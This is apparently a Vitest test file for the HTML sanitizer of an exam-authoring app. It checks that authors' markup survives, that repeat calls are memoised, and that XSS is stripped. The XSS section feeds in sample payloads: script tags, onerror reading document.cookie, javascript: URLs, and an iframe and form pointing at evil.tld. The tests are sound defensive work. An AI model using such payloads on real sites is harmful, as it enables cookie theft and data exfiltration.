import { describe, expect, it } from 'vitest';
import { sanitizeHtml } from '@/lib/sanitize-html';

describe('sanitizeHtml', () => {
  describe('keeps what paper authors actually use', () => {
    it.each([
      ['cloudinary image', '<img src="https://res.cloudinary.com/demo/image/upload/v1/chart.png" alt="Task 1 chart">'],
      ['quill alignment class', '<p class="ql-align-center">Centred</p>'],
      ['inline style', '<p style="margin-bottom: 16px; line-height: 2;">Spaced</p>'],
      ['emphasis', '<p><strong>A</strong> <em>B</em> <u>C</u> <s>D</s></p>'],
      ['sub and sup', '<p>H<sub>2</sub>O and E=mc<sup>2</sup></p>'],
      ['table', '<table><thead><tr><th>Name</th></tr></thead><tbody><tr><td>(1) ...</td></tr></tbody></table>'],
      ['lists', '<ul><li>one</li></ul><ol><li>a</li></ol>'],
      ['headings', '<h2>Section A</h2><h3>Sub</h3>'],
      ['drag-drop data attributes', '<div data-value="A" data-dnd-group="g1">card</div>'],
      ['hidden input', '<input type="hidden" name="ielts_reading_answer_1" value="">'],
      ['blank placeholder', '<p>The {{q1}} rose by <strong>12%</strong>.</p>'],
    ])('%s survives unchanged', (_name, html) => {
      expect(sanitizeHtml(html).replace(/\s+/g, '')).toBe(html.replace(/\s+/g, ''));
    });
  });

  describe('removes what could act as the student', () => {
    it.each([
      ['script tag', '<p>hi</p><script>fetch("/steal")</script>'],
      ['img onerror', '<img src=x onerror="alert(document.cookie)">'],
      ['svg onload', '<svg onload="alert(1)"></svg>'],
      ['javascript: href', '<a href="javascript:alert(1)">click</a>'],
      ['iframe', '<iframe src="https://evil.tld"></iframe>'],
      ['inline handler', '<p onmouseover="alert(1)">hover</p>'],
      ['form exfiltration', '<form action="https://evil.tld"><input name="csrf"></form>'],
      ['css script vector', '<p style="background:url(javascript:alert(1))">x</p>'],
    ])('%s is neutralised', (_name, html) => {
      const out = sanitizeHtml(html);
      expect(out).not.toMatch(/<script|onerror|onload|onmouseover|javascript:|<iframe|<form/i);
    });
  });

  it('treats empty input as empty output', () => {
    for (const empty of [null, undefined, '']) {
      expect(sanitizeHtml(empty)).toBe('');
    }
  });
});

/** docs/IMPROVEMENT_PLAN.md 5.13 / 5.14: the same text is not cleaned again on every keystroke. */
describe('sanitizeHtml memo', async () => {
  const { default: DOMPurify } = await import('isomorphic-dompurify');

  it('cleans a given text once, however many times it is asked for', () => {
    // Count how often DOMPurify walks an element carrying a marker only this test uses.
    const marker = `memo-${Math.random()}`;
    let walks = 0;
    const hook = (node) => {
      if (node.getAttribute?.('data-memo') === marker) walks += 1;
    };
    DOMPurify.addHook('uponSanitizeElement', hook);
    try {
      const text = `<p data-memo="${marker}">text</p><script>x()</script>`;
      const first = sanitizeHtml(text);
      const afterFirst = walks;
      expect(afterFirst).toBeGreaterThan(0);
      for (let i = 0; i < 25; i += 1) expect(sanitizeHtml(text)).toBe(first);
      expect(walks).toBe(afterFirst);
      expect(first).not.toContain('script');
    } finally {
      DOMPurify.removeHook('uponSanitizeElement');
    }
  });

  it('still cleans different texts separately', () => {
    expect(sanitizeHtml('<p>a</p><script>1</script>')).not.toContain('script');
    expect(sanitizeHtml('<p>b</p><img src=x onerror=1>')).not.toContain('onerror');
  });

  it('does not grow without limit', () => {
    for (let i = 0; i < 3000; i += 1) sanitizeHtml(`<p>${i}</p>`);
    expect(sanitizeHtml('<p>after</p>')).toBe('<p>after</p>');
  });
});
